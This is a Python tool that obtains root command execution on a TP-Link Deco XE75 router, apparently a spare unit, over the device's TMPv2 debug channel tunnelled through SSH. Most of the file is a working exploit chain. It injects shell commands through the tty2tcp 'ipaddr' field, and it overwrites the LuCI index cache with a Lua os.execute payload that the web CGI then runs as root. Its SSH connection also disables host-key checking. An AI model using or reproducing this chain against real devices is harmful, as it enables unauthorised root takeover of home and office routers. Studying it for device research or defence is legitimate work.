"""Root control channel for the Deco XE75 spare.

Transport: `ssh -W 127.0.0.1:20002` over the installed root key (Dropbear on
20001 permits TCP forwarding only), then TMPv2 opcodes:
  0xC456  write file as root
  0x00F0  read file as root
  0xC505  tty2tcp start -> command injection as root

The run() helper writes the command to a per-call /tmp/.deco_cmd_<nonce>,
injects a fixed sh runner, then polls /tmp/.deco_out_<nonce> for a completion
marker. Unique paths keep concurrent clients (for example the cockpit sampler
and a CLI session) from overwriting each other's command.

Usage:
  python tools/deco_root.py "id; iwconfig 2>&1"
  python tools/deco_root.py --read /etc/config/wireless
  python tools/deco_root.py --write /tmp/x --content-file local.txt

Env: DECO_HOST (default 192.168.68.1), DECO_KEY (default work/keys/deco_root_key).
"""
import argparse
import json
import os
import queue
import shutil
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
import uuid

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import deco_filepush as d  # framing + Session

FILE_PUSH = 0xC456
READ_FILE = 0x00F0
TTY2TCP = 0xC505

# 1.5.1 validates 0xC505's ipaddr/port, so the injection is gone. The file
# write path is still root, and /www/cgi-bin/luci loads this cache as Lua, so
# writing a payload here and requesting the CGI runs it as root.
CACHE_PATH = "/tmp/luci-indexcache"
CACHE_CGI = "/cgi-bin/luci/admin"
CACHE_EXEC_FALLBACK = True
_cache_exec_lock = threading.Lock()

# tmpfs hygiene: every staged command leaves /tmp/.deco_* files on the device,
# and on 1.5.1 the TTY2TCP path fails, so run_via_cache's .sh/.out/.rc staging
# is the common case. Nothing deleted them: the G4 soak on .93 accumulated
# ~9,400 orphans (37 MB of tmpfs = RAM) in 40 h, which was the entire
# MemAvailable decline (2026-12-08). Every staged script therefore starts with
# a sweep that removes .deco_* files whose mtime is older than 15 minutes;
# in-flight probes are seconds old and safe. The vendor BusyBox v1.22.1 find
# has no -mmin/-delete, so the age check is stat -c %Y in a shell loop.
TMPFS_SWEEP_AGE_S = 900
TMPFS_SWEEP = (
    "now=$(date +%s)\n"
    "for f in /tmp/.deco_cache_* /tmp/.deco_cmd_* /tmp/.deco_out_*; do\n"
    "  [ -f \"$f\" ] || continue\n"
    "  m=$(stat -c %Y \"$f\" 2>/dev/null) || continue\n"
    f"  [ $(( now - m )) -gt {TMPFS_SWEEP_AGE_S} ] && rm -f \"$f\"\n"
    "done\n"
)

HOST = os.environ.get("DECO_HOST", "192.168.68.1")
KEY = os.environ.get("DECO_KEY", os.path.join(os.path.dirname(__file__), "..", "work", "keys", "deco_root_key"))

# The TMPv2 file write (0xC456) carries one JSON payload per frame and
# deco_filepush.tpacket rejects anything over 8156 bytes. The collector
# script plus the sweep prefix went over it on 2026-12-08 (every node:
# "invalid payload"), so long commands are staged as <path>.partNN pieces
# and the runner reassembles them with cat before executing.
STAGE_PAYLOAD_LIMIT = 8156
STAGE_MARGIN = 96


def stage_payload_size(path, content):
    """The exact FILE_PUSH frame payload size for one write."""
    return len(json.dumps({"params": {"file": path, "content": content}},
                          separators=(",", ":")).encode())


def split_content(path, content):
    """Split content into pieces whose payloads fit the frame limit."""
    limit = STAGE_PAYLOAD_LIMIT - STAGE_MARGIN
    if stage_payload_size(path, content) <= limit:
        return [content]
    # The pieces land at <path>.partNN; measure against that suffix so the
    # margin actually covers it.
    part_path = path + ".part00"
    parts = []
    rest = content
    while rest:
        low, high = 1, len(rest)
        while low < high:
            middle = (low + high + 1) // 2
            if stage_payload_size(part_path, rest[:middle]) <= limit:
                low = middle
            else:
                high = middle - 1
        parts.append(rest[:low])
        rest = rest[low:]
    if len(parts) > 100:
        # .partNN zero-pads to two digits; from piece 101 the glob would
        # sort part100 before part11 and reassemble the script wrongly.
        raise ValueError("more than 100 pieces: glob order cannot be trusted")
    return parts


class PipeChannel:
    """File-like adapter over an `ssh -W` subprocess."""

    def __init__(self, proc):
        self.proc = proc
        self.buf = bytearray()
        self.q = queue.Queue()
        self.timeout = 20.0
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        fd = self.proc.stdout.fileno()
        try:
            while True:
                chunk = os.read(fd, 4096)
                if not chunk:
                    break
                self.q.put(chunk)
        finally:
            self.q.put(None)

    def sendall(self, data):
        self.proc.stdin.write(data)
        self.proc.stdin.flush()

    def settimeout(self, seconds):
        self.timeout = seconds

    def recv(self, n):
        deadline = time.monotonic() + self.timeout
        while len(self.buf) < n:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            try:
                chunk = self.q.get(timeout=remaining)
            except queue.Empty:
                break
            if chunk is None:
                break
            self.buf.extend(chunk)
        out = bytes(self.buf[:n])
        del self.buf[:n]
        return out

    def close(self):
        try:
            self.proc.terminate()
            self.proc.wait(timeout=3)
        except Exception:
            self.proc.kill()


def open_channel(host=HOST, key=KEY, connect_timeout=None):
    ssh = shutil.which("ssh")
    if not ssh:
        raise RuntimeError("ssh client not found")
    options = [
        "-p", "20001", "-i", key, "-o", "IdentitiesOnly=yes",
        "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PubkeyAcceptedAlgorithms=+ssh-rsa", "-o", "LogLevel=ERROR",
    ]
    if connect_timeout is not None:
        options += ["-o", f"ConnectTimeout={connect_timeout}"]
    proc = subprocess.Popen(
        [ssh, *options, "-W", "127.0.0.1:20002", f"root@{host}"],
        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
    )
    chan = PipeChannel(proc)
    try:
        session = d.Session(chan)
        session.associate()
    except Exception:
        chan.close()
        raise
    session.host = host
    return proc, chan, session


def call(session, opcode, payload):
    return session._exchange(
        opcode, json.dumps(payload, separators=(",", ":")).encode()
    ).decode("latin-1")


def read_file(session, path, retries=4):
    last = None
    for _ in range(retries):
        try:
            resp = json.loads(call(session, READ_FILE, {"params": {"file": path}}))
            if resp.get("error_code") == 0 and "result" in resp:
                return resp["result"]["data"]
            last = resp
        except Exception as exc:
            last = exc
        time.sleep(0.15)
    raise RuntimeError(f"read {path} failed: {last!r}")


def write_file(session, path, content):
    resp = json.loads(call(session, FILE_PUSH, {"params": {"file": path, "content": content}}))
    if resp.get("error_code") != 0:
        raise RuntimeError(f"write {path} failed: {resp!r}")
    return resp


def run_via_cache(session, host, cmd, timeout=30):
    """Run cmd as root through the LuCI route cache (needed on 1.5.1).

    The debug channel still writes files as root, and /www/cgi-bin/luci loads
    /tmp/luci-indexcache as Lua. Stage the command in a script, overwrite the
    cache with a chunk that runs it and records the status, then request the
    CGI. The chunk removes the cache so LuCI rebuilds the real one.
    """
    nonce = uuid.uuid4().hex
    script = "/tmp/.deco_cache_%s.sh" % nonce
    out = "/tmp/.deco_cache_%s.out" % nonce
    rc = "/tmp/.deco_cache_%s.rc" % nonce
    body = TMPFS_SWEEP + (cmd if cmd.endswith("\n") else cmd + "\n")
    parts = split_content(script, body)
    with _cache_exec_lock:
        if len(parts) == 1:
            write_file(session, script, parts[0])
            command = "/bin/sh %s > %s 2>&1; echo $? > %s" % (script, out, rc)
        else:
            # Over the frame limit: stage as .partNN pieces and reassemble
            # with cat on the device. The rc must capture the shell's exit
            # code, not the cleanup's, hence rc=$? before the rm. A failed
            # cat reports rc=97 with a STAGE_ERROR line instead of running
            # a partial script.
            for index, part in enumerate(parts):
                write_file(session, "%s.part%02d" % (script, index), part)
            command = ("if cat %s.part* > %s; then /bin/sh %s > %s 2>&1; rc=$?; "
                       "else echo 'STAGE_ERROR: reassembly failed' > %s; rc=97; fi; "
                       "rm -f %s.part*; echo $rc > %s"
                       % (script, script, script, out, out, script, rc))
        payload = ('os.execute("%s")\n'
                   'os.remove("%s")\n'
                   "return {}\n" % (command, CACHE_PATH))
        write_file(session, CACHE_PATH, payload)
        request = urllib.request.Request(
            "http://%s%s" % (host, CACHE_CGI), headers={"User-Agent": "deco-root"},
        )
        try:
            # The trigger is best-effort: the staged script runs on the device
            # regardless of whether the CGI response comes back. uhttpd
            # serialises CGIs (-A 1) and flaps under reload churn, so the
            # response can be lost or queued for minutes (field testing 2026-12-07:
            # the reload completed rc=0 while every trigger timed out on the
            # response path). The rc-file poll below rides the root channel
            # (TMPv2 0x00F0 over ssh -W), not uhttpd, and is the source of
            # truth. Budget covers the < ~55 s script invariant + pickup.
            urllib.request.urlopen(
                request, timeout=min(max(timeout + 10, 15), 90),
            ).close()
        except urllib.error.HTTPError:
            pass  # the payload returns an empty route table, so 404 is expected
        except Exception:
            pass  # response lost; fall through to the rc-file poll
        deadline = time.monotonic() + max(timeout, 5)
        while True:
            try:
                status = read_file(session, rc, retries=1).strip()
            except Exception:
                status = None
            if status is not None:
                break
            if time.monotonic() > deadline:
                raise TimeoutError(
                    "cache exec did not finish within %ss" % timeout,
                )
            time.sleep(0.2)
        try:
            output = read_file(session, out, retries=1)
        except Exception:
            output = ""
        session.exec_path = "cache"
        return output


def run(session, cmd, timeout=30):
    nonce = uuid.uuid4().hex
    marker = f"__DECO_DONE_{nonce}__"
    cmd_path = f"/tmp/.deco_cmd_{nonce}"
    out_path = f"/tmp/.deco_out_{nonce}"
    body = TMPFS_SWEEP + (cmd if cmd.endswith("\n") else cmd + "\n")
    parts = split_content(cmd_path, body)
    if len(parts) == 1:
        write_file(session, cmd_path, parts[0])
        inject = (f"127.0.0.1; sh {cmd_path} > {out_path} 2>&1; "
                  f"echo {marker} >> {out_path}; rm -f {cmd_path}; #")
    else:
        # Over the frame limit: stage as .partNN pieces and reassemble with
        # cat in the injected command; a failed cat reports STAGE_ERROR
        # instead of running a partial script.
        for index, part in enumerate(parts):
            write_file(session, "%s.part%02d" % (cmd_path, index), part)
        inject = (f"127.0.0.1; if cat {cmd_path}.part* > {cmd_path}; "
                  f"then sh {cmd_path} > {out_path} 2>&1; "
                  f"else echo 'STAGE_ERROR: reassembly failed' > {out_path}; "
                  f"fi; echo {marker} >> {out_path}; "
                  f"rm -f {cmd_path} {cmd_path}.part*; #")
    resp = json.loads(call(session, TTY2TCP, {"params": {"ipaddr": inject, "port": "1"}}))
    if resp.get("error_code") != 0:
        host = getattr(session, "host", None)
        if host and CACHE_EXEC_FALLBACK:
            return run_via_cache(session, host, cmd, timeout=timeout)
        raise RuntimeError(f"inject failed: {resp!r}")
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            out = read_file(session, out_path, retries=1)
        except Exception:
            time.sleep(0.15)
            continue
        if marker in out:
            session.exec_path = "inject"
            return out.split(marker)[0]
        time.sleep(0.15)
    raise TimeoutError(f"command did not finish within {timeout}s")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", nargs="?")
    ap.add_argument("--read")
    ap.add_argument("--write")
    ap.add_argument("--content")
    ap.add_argument("--content-file")
    ap.add_argument("--timeout", type=float, default=30)
    ap.add_argument("--host", default=HOST)
    ap.add_argument("--key", default=KEY)
    args = ap.parse_args()
    proc, chan, session = open_channel(args.host, args.key)
    try:
        if args.read:
            sys.stdout.write(read_file(session, args.read))
        elif args.write:
            if args.content_file:
                content = open(args.content_file, encoding="utf-8").read()
            elif args.content is not None:
                content = args.content
            else:
                ap.error("--write needs --content or --content-file")
            print(json.dumps(write_file(session, args.write, content)))
        elif args.cmd:
            sys.stdout.write(run(session, args.cmd, args.timeout))
        else:
            ap.error("give a command, --read or --write")
    finally:
        chan.close()


if __name__ == "__main__":
    main()
